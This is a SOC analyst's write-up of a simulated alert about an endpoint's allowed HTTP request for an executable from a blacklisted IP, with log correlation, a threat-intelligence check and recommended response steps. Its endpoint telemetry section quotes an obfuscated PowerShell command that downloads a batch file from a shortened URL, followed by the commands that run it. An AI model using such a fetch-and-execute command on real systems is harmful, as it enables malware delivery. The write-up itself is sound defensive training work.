# SOC112 — Traffic to Blacklisted IP

**Platform:** Hack The Box — SOC Range  
**Alert ID:** 43  
**Detection Rule:** SOC112  
**Incident Type:** Proxy  
**Severity:** Critical  
**Status:** Closed  
**Verdict:** True Positive

## Completion Proof

The SOC Range simulator recorded a score of **10/10**, a **100% success rate**, and an **8-minute investigation time**.

![SOC112 completion proof showing the closed alert and simulator results](./evidence/soc112-completion-proof.png)

## Overview

The alert reported an HTTP request from the internal endpoint **172.16.17.21 (Jack)** to **193.239.147.32**, requesting an executable named **OBBBOP.exe**. The proxy and firewall records show that the traffic was allowed.

Endpoint process telemetry also contained obfuscated PowerShell activity that used .NET WebClient DownloadFile to retrieve a batch file from a shortened URL, followed by commands invoking the batch file through PowerShell and Windows Command Shell.

The combination of suspicious outbound traffic, threat-intelligence results, and obfuscated download activity supports a True Positive classification. The available evidence does not establish that OBBBOP.exe was successfully downloaded or executed, nor does it prove that the separate a.bat activity and the OBBBOP.exe request were part of the same execution chain.

## Alert Details

| Field | Value |
|---|---|
| Alert ID | 43 |
| Detection Rule | SOC112 — Traffic to Blacklisted IP |
| Alert dispatched | Sun, Jan 31, 2021, 08:02 (as displayed by the platform) |
| Raw proxy / firewall event | Jan 31, 2021, 11:02 (timezone not specified) |
| Username | jack2021 |
| Source hostname | Jack |
| Source address | 172.16.17.21 |
| Source port | 23112 |
| Destination address | 193.239.147.32 |
| Destination port | 80 / HTTP |
| Request | GET http://193.239.147.32/OBBBOP.exe |
| User-Agent | PowerShell/6.0 |
| Device action | Allowed |

## Investigation

### 1. Proxy and Firewall Correlation

The proxy log records an HTTP GET request from **172.16.17.21:23112** to **193.239.147.32:80** for **/OBBBOP.exe**.

A firewall event records the same source address, source port, destination address, destination port, and timestamp. This corroborates the network connection and shows that the device action was **Allowed**, rather than blocked.

The PowerShell/6.0 User-Agent is consistent with a request made by a PowerShell-based process. By itself, a User-Agent does not identify the exact process or prove what happened to the requested file.

### 2. Threat-Intelligence Validation

The VirusTotal report supplied during the investigation showed multiple security vendors classifying the destination IP or URL as malicious, malware-related, or phishing-related. Other vendors returned clean or unrated results.

**Historical-context limitation:** the report snapshot displayed a URL-report timestamp of Oct 6, 2026, while the simulated alert is dated Jan 31, 2021. This later reputation result supports the current assessment of the indicator, but it cannot establish that the IP was already classified as malicious in January 2021.

### 3. Endpoint Process Evidence

The endpoint process telemetry showed the following command lines:

**10:15 — Obfuscated PowerShell download command**

    cmd /c po^wershe^ll -w 1 (nEw-oB`jecT Net.WebCL`I`eNT).(Down+loadFile).Invoke(http://rebrand.ly/WdBPApoMACRO,a.bat)

The command contains obfuscation and invokes .NET WebClient DownloadFile to request a.bat from a shortened URL.

**10:16 — PowerShell invocation**

    powershell -w 1 ./a.bat

**10:17 — Windows Command Shell invocation**

    C:/Windows/system32/cmd.exe /c C:/Users/admin/Documents/a.bat

These entries indicate that commands to invoke the batch file were recorded. The supplied process rows do not independently establish the file's contents, successful completion, or resulting impact.

The process telemetry also does not prove that the a.bat activity caused the separate HTTP request for OBBBOP.exe. The two observations are treated as correlated suspicious evidence on the same endpoint, not as a proven single execution chain.

### 4. Evidence Assessment

| Evidence | Assessment |
|---|---|
| Proxy GET request to 193.239.147.32 for OBBBOP.exe | Observed |
| Matching firewall event | Observed; traffic was allowed |
| PowerShell/6.0 User-Agent | Observed; consistent with scripted HTTP activity |
| Multiple malicious threat-intelligence verdicts | Present in the later VirusTotal report |
| Obfuscated PowerShell WebClient DownloadFile command | Observed in endpoint process telemetry |
| PowerShell and CMD invocations of a.bat | Observed as command-line entries |
| Successful download or execution of OBBBOP.exe | Not established by the supplied logs |
| Causal link between a.bat and OBBBOP.exe | Not established |

## Verdict

**True Positive.**

The alert represents suspicious activity rather than a benign event: the endpoint made an allowed HTTP request to an IP that received multiple malicious threat-intelligence verdicts in the supplied report, and endpoint telemetry contained obfuscated PowerShell download activity followed by batch-file invocation commands.

This classification is consistent with the SOC Range playbook results:

- **Analyze URL Address:** Malicious.
- **Has Anyone Accessed IP/URL/Domain?:** Accessed.
- **Alert classification:** True Positive.

The verdict does not mean that every stage of the suspected activity was confirmed. In particular, successful retrieval or execution of OBBBOP.exe and the relationship between the two observed download paths remain unverified.

## Recommended Response Actions

The following are recommendations for a real incident-response workflow; they were not actions performed as part of this simulator result.

1. Isolate the affected endpoint according to the organization's incident-response procedure.
2. Preserve endpoint, proxy, firewall, and process evidence before remediation.
3. Collect and analyze the relevant files, including a.bat and any available copy of OBBBOP.exe; calculate cryptographic hashes and inspect them in a controlled environment.
4. Block the destination IP, URL, and related indicators where appropriate, and review the shortened URL's resolved destination using approved threat-intelligence procedures.
5. Search proxy, firewall, DNS, and endpoint telemetry for other hosts communicating with the same indicators.
6. Escalate to Incident Response for scoping, persistence checks, and recovery decisions.

## Key Takeaways

- Correlating proxy and firewall records can confirm that a connection was allowed.
- A PowerShell User-Agent is a useful clue, but it is not conclusive process attribution.
- Obfuscated PowerShell and WebClient DownloadFile are suspicious behaviors that warrant endpoint investigation.
- Threat-intelligence results must be interpreted in the context of when the lookup was performed.
- A network request does not, by itself, prove a successful download or execution.
- A defensible SOC report separates observed evidence, analytical conclusions, and recommended response actions.

## Simulator Result

| Metric | Result |
|---|---:|
| Score | 10/10 |
| Success rate | 100% |
| Investigation time | 8 minutes |
| Final classification | True Positive |

---

[Back to SOC Range Alerts](../README.md) · [Back to SOC Range](../../README.md) · [Back to Hack The Box](../../../README.md)
